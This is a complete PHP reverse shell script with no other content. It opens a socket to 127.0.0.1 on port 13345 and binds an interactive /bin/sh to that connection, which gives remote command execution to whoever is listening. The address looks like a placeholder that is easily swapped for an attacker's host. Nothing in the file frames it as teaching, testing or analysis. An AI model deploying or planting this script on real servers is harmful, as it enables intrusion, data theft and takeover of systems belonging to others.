<?php
$sock = fsockopen('127.0.0.1', 13345, $errno, $errstr, 5);

if (!$sock) {
    die("Connection failed: $errstr ($errno)");
}

$descriptors = [
    0 => $sock,
    1 => $sock,
    2 => $sock
];

$process = proc_open('/bin/sh -i', $descriptors, $pipes);

if (is_resource($process)) {
    proc_close($process);
}
?>
